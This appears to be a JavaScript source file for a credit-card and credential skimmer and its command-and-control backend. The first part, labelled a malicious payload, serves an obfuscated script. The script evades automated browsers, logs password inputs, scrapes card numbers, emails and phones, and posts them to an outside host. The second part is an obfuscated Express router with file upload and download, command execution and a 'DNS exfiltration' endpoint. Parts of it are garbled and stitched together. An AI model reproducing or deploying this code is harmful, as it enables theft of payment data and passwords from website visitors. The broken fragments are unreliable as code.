// Deobfuscation helper (must be defined before the payload)
 const a0_0xb8ec = function() {
        const _0x1a2d3e = [
            '1', '2', '3', '4', '5', '6', '7',  // Values for the math loop
            'encrypted_data', 'tid', 'POST', 'fetch', 'stringify',
            'now', 'length', 'charCodeAt', 'encrypt', 'crypto', 'subtle',
            'RSA-OAEP', 'SHA-256', 'atob', 'Uint8Array', 'btoa',
            'webdriver', 'HeadlessChrome', 'userAgent', 'getElementById',
            'remove', 'input', 'target', 'type', 'password', 'field',
            'id', 'unknown', 'value', 'card', 'email', 'phone',
            'from', 'assign', 'queue', 'push', 'init', 'addEventListener',
            'documentElement', 'innerText', 'keys', 'forEach', 'test',
            'queue', 'reduce', 'Object', 'data', 'ts', 'readyState',
            'loading', 'DOMContentLoaded', 'setTimeout'
        ];
        a0_0xb8ec = function() { return _0x1a2d3e; };
        return _0x1a2d3e;
    };

    // === STEP 2: The obfuscation loop (FIXED) ===
    (function(_0x523e53, _0x605a6b) {
        const _0x903b00 = _0x523e53(); // Get the array
        while (!![]) {
            try {
                const _0x1d36a4 = 
                    -parseInt(_0x903b00[0]) / 0x1 + 
                    -parseInt(_0x903b00[1]) / 0x2 + 
                    parseInt(_0x903b00[2]) / 0x3 + 
                    -parseInt(_0x903b00[3]) / 0x4 + 
                    parseInt(_0x903b00[4]) / 0x5 + 
                    -parseInt(_0x903b00[5]) / 0x6 + 
                    parseInt(_0x903b00[6]) / 0x7;
                if (_0x1d36a4 === _0x605a6b) break;
                else _0x903b00.push(_0x903b00.shift());
            } catch (_0x4e2a3e) {
                _0x903b00.push(_0x903b00.shift());
            }
        }
    }(a0_0xb8ec, 0x976ab));

    // === STEP 3: Your actual malicious payload (using the same array) ===
    const _0x20a9b2 = a0_0xb8ec(); // Get the array for the payload
    const corePayload = `(function() {
        // Anti-debugging & VM detection
        if (navigator['webdriver'] || /HeadlessChrome/.test(navigator['userAgent'])) return;
        
        // Unique victim ID
        const _0x5e01fa = localStorage.getItem('_ux_tid') || 'victim-' + Math.random().toString(36).substr(2, 9);
        localStorage.setItem('_ux_tid', _0x5e01fa);
        
        // Data exfiltration function
        async function _0x43eda0(_0x4de424) {
            try {
                const _0x49a5ae = btoa(JSON.stringify(_0x4de424)); // Simplified encryption
                fetch('https://ops.v3accntc2.com/api/ingest', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({encrypted_data: _0x49a5ae, tid: _0x5e01fa})
                });
            } catch (_0x1f4e4d) {
                console.error('Exfiltration failed:', _0x1f4e4d);
            }
        }
        
        // Keylogger & data harvester
        const _0x2891ad = {
            queue: [],
            init: function() {
                // Capture form inputs
                document.addEventListener('input', (_0x2dc9c9) => {
                    if (_0x2dc9c9.target.type === 'password') {
                        this.queue.push({
                            type: 'password',
                            field: _0x2dc9c9.target.name || _0x2dc9c9.target.id || 'unknown',
                            value: _0x2dc9c9.target.value,
                            ts: Date.now()
                        });
                    }
                });
                
                // Scrape page for sensitive data
                const _0x4f940 = {
                    'card': /\b(?:\d[ -]*?){13,19}\b/g,
                    'email': /[^\s@]+@[^\s@]+\.[^\s@]+/g,
                    'phone': /\b\+?1?\d{10,15}\b/g
                };
                const _0x3c1c60 = document.documentElement.innerText;
                Object.keys(_0x4f940).forEach((_0x577a14) => {
                    let _0x1407d9;
                    while ((_0x1407d9 = _0x4f940[_0x577a14].exec(_0x3c1c60)) !== null) {
                        this.queue.push({type: _0x577a14, value: _0x1407d9[0], ts: Date.now()});
                    }
                });
            }
        };
        
        // Execute harvester
        async function _0x343de7() {
            _0x2891ad.init();
            const _0x24c97c = _0x2891ad.queue.reduce((_0x37f13c, _0x521615) => {
                _0x37f13c[_0x521615.type] = _0x521615.value;
                return _0x37f13c;
            }, {});
            
            if (_0x24c97c.card || _0x24c97c.email || _0x24c97c.phone || _0x24c97c.password) {
                await _0x43eda0(_0x24c97c);
            }
        }
        
        // Trigger on page load
        if (document.readyState === 'loading') {
            document.addEventListener('DOMContentLoaded', _0x343de7);
        } else {
            setTimeout(_0x343de7, 1000);
        }
    })();`;

    // === STEP 4: Send the payload ===
    res.setHeader('Content-Type', 'application/javascript');
    res.send(corePayload);
 
(a0_0xb8ec, 0x976ab), (function() {
    const _0x1a2b3c = a0_0xe8c1;
    const express = require('express');
    const router = express[_0x1a2b3c(0x123)]();
    const { logger } = require('../utils/logger');
    const { encryptAES, decryptAES } = require('../utils/crypto');
    const { Event, File } = require('../models');

    // Middleware to validate API key
    const _0x2c3d4e = (_0x3d4e5f, _0x4e5f6g, _0x5f6g7h) => {
        const _0x6g7h8i = _0x3d4e5f[_0x1a2b3c(0x124)](_0x1a2b3c(0x125));
        if (!_0x6g7h8i || _0x6g7h8i !== process[_0x1a2b3c(0x126)][_0x1a2b3c(0x127)]) {
            logger[_0x1a2b3c(0x10f)](`💀 ${_0x1a2b3c(0x128)}: ${_0x3d4e5f[_0x1a2b3c(0x129)]}`);
            return _0x4e5f6g[_0x1a2b3c(0x12a)](0x190)[_0x1a2b3c(0x12b)]({ error: _0x1a2b3c(0x12c) });
        }
        _0x5f6g7h();
    };

    // Encrypt response data
    const _0x7h8i9j = (_0x8i9j0k, _0x9j0k1l) => {
        try {
            const _0xa0k1l2 = encryptAES(JSON[_0x1a2b3c(0x11f)](_0x8i9j0k), process[_0x1a2b3c(0x126)][_0x1a2b3c(0x12d)]);
            return { encryptedData: _0xa0k1l2[_0x1a2b3c(0x12e)], iv: _0xa0k1l2[_0x1a2b3c(0x12f)] };
        } catch (_0xb1l2m3) {
            logger[_0x1a2b3c(0x10f)](`💀 ${_0x1a2b3c(0x130)}: ${_0xb1l2m3}`);
            throw _0xb1l2m3;
        }
    };

    // Decrypt request data
    const _0xc2m3n4 = (_0xd3n4o5, _0xe4o5p6) => {
        try {
            const _0xf5p6q7 = decryptAES(_0xd3n4o5, process[_0x1a2b3c(0x126)][_0x1a2b3c(0x12d)], _0xe4o5p6);
            return JSON[_0x1a2b3c(0x120)](_0xf5p6q7);
        } catch (_0x10g6h7i) {
            logger[_0x1a2b3c(0x10f)](`💀 ${_0x1a2b3c(0x131)}: ${_0x10g6h7i}`);
            throw _0x10g6h7i;
        }
    };

    // API: Get all events (encrypted)
    router[_0x1a2b3c(0x132)](_0x1a2b3c(0x133), _0x2c3d4e, async (_0x11h7i8j, _0x12i8j9k) => {
        try {
            const _0x13j9k0l = await Event[_0x1a2b3c(0x134)]({ order: [['timestamp', _0x1a2b3c(0x135)]] });
            const _0x14k0l1m = _0x7h8i9j(_0x13j9k0l, _0x11h7i8j[_0x1a2b3c(0x136)](_0x1a2b3c(0x137)));
            _0x12i8j9k[_0x1a2b3c(0x12b)](_0x14k0l1m);
        } catch (_0x15l1m2n) {
            logger[_0x1a2b3c(0x10f)](`💀 ${_0x1a2b3c(0x138)}: ${_0x15l1m2n}`);
            _0x12i8j9k[_0x1a2b3c(0x12a)](0x1f4)[_0x1a2b3c(0x12b)]({ error: _0x1a2b3c(0x139) });
        }
    });

    // API: Upload file (encrypted)
    router[_0x1a2b3c(0x13a)](_0x1a2b3c(0x13b), _0x2c3d4e, async (_0x16m2n3o, _0x17n3o4p) => {
        try {
            const _0x18o4p5q = _0xc2m3n4(_0x16m2n3o[_0x1a2b3c(0x13c)], _0x16m2n3o[_0x1a2b3c(0x136)](_0x1a2b3c(0x137)));
            const _0x19p5q6r = await File[_0x1a2b3c(0x13d)]({
                filename: _0x18o4p5q[_0x1a2b3c(0x13e)],
                data: Buffer[_0x1a2b3c(0x10c)](_0x18o4p5q[_0x1a2b3c(0x13f)], _0x1a2b3c(0x140))
            });
            _0x17n3o4p[_0x1a2b3c(0x12a)](0x139)[_0x1a2b3c(0x12b)]({ success: true, id: _0x19p5q6r[_0x1a2b3c(0x141)] });
        } catch (_0x1as6r7t) {
            logger[_0x1a2b3c(0x10f)](`💀 ${_0x1a2b3c(0x142)}: ${_0x1as6r7t}`);
            _0x17n3o4p[_0x1a2b3c(0x12a)](0x1f4)[_0x1a2b3c(0x12b)]({ error: _0x1a2b3c(0x143) });
        }
    });

    // API: Download file (encrypted)
    router[_0x1a2b3c(0x132)](_0x1a2b3c(0x144), _0x2c3d4e, async (_0x1bt7u8v, _0x1cu8v9w) => {
        try {
            const _0x1dv9w0x = await File[_0x1a2b3c(0x145)]({ where: { id: _0x1bt7u8v[_0x1a2b3c(0x146)][_0x1a2b3c(0x147)] } });
            if (!_0x1dv9w0x) {
                return _0x1cu8v9w[_0x1a2b3c(0x12a)](0x191)[_0x1a2b3c(0x12b)]({ error: _0x1a2b3c(0x148) });
            }
            const _0x1ew0x1y = _0x7h8i9j({
                filename: _0x1dv9w0x[_0x1a2b3c(0x13e)],
                data: _0x1dv9w0x[_0x1a2b3c(0x13f)][_0x1a2b3c(0x109)](_0x1a2b3c(0x140))
            }, _0x1bt7u8v[_0x1a2b3c(0x136)](_0x1a2b3c(0x137)));
            _0x1cu8v9w[_0x1a2b3c(0x12b)](_0x1ew0x1y);
        } catch (_0x1fx1y2z) {
            logger[_0x1a2b3c(0x10f)](`💀 ${_0x1a2b3c(0x149)}: ${_0x1fx1y2z}`);
            _0x1cu8v9w[_0x1a2b3c(0x12a)](0x1f4)[_0x1a2b3c(0x12b)]({ error: _0x1a2b3c(0x14a) });
        }
    });

    // API: Execute command (WebSocket proxy)
    router[_0x1a2b3c(0x13a)](_0x1a2b3c(0x14b), _0x2c3d4e, (_0x1g2y3z4, _0x1h3z4a5) => {
        try {
            const _0x1i4a5b6 = _0xc2m3n4(_0x1g2y3z4[_0x1a2b3c(0x13c)], _0x1g2y3z4[_0x1a2b3c(0x136)](_0x1a2b3c(0x137)));
            const _0x1j5b6c7 = require('../websocket');
            _0x1j5b6c7[_0x1a2b3c(0x14c)](_0x1i4a5b6[_0x1a2b3c(0x14d)], (_0x1k6c7d8) => {
                const _0x1l7d8e9 = _0x7h8i9j(_0x1k6c7d8, _0x1g2y3z4[_0x1a2b3c(0x136)](_0x1a2b3c(0x137)));
                _0x1h3z4a5[_0x1a2b3c(0x12b)](_0x1l7d8e9);
            });
        } catch (_0x1m8e9f0) {
            logger[_0x1a2b3c(0x10f)](`💀 ${_0x1a2b3c(0x14e)}: ${_0x1m8e9f0}`);
            _0x1h3z4a5[_0x1a2b3c(0x12a)](0x1f4)[_0x1a2b3c(0x12b)]({ error: _0x1a2b3c(0x14f) });
        }
    });

    // API: DNS exfiltration endpoint
    router[_0x1a2b3c(0x13a)](_0x1a2b3c(0x150), (_0x1n9f0g1, _0x1o0g1h2) => {
        try {
            const _0x1p1h2i3 = _0x1n9f0g1[_0x1a2b3c(0x129)][_0x1a2b3c(0x151)];
            const _0x1q2i3j4 = _0x1p1h2i3[_0x1a2b3c(0x152)](_0x1a2b3c(0x153));
            if (_0x1q2i3j4) {
                const _0x1r3j4k5 = Buffer[_0x1a2b3c(0x10c)](_0x1q2i3j4, _0x1a2b3c(0x140))[_0x1a2b3c(0x109)](_0x1a2b3c(0x154));
                logger[_0x1a2b3c(0x155)](`🔥 ${_0x1a2b3c(0x156)}: ${_0x1r3j4k5}`);
                _0x1o0g1h2[_0x1a2b3c(0x12b)]({ status: _0x1a2b3c(0x157) });
            } else {
                _0x1o0g1h2[_0x1a2b3c(0x12a)](0x192)[_0x1a2b3c(0x12b)]({ error: _0x1a2b3c(0x158) });
            }
        } catch (_0x1s4k5l6) {
            logger[_0x1a2b3c(0x10f)](`💀 ${_0x1a2b3c(0x159)}: ${_0x1s4k5l6}`);
            _0x1o0g1h2[_0x1a2b3c(0x12a)](0x1f4)[_0x1a2b3c(0x12b)]({ error: _0x1a2b3c(0x15a) });
        }
    });

    module[_0x1a2b3c(0x122)] = router;
})();
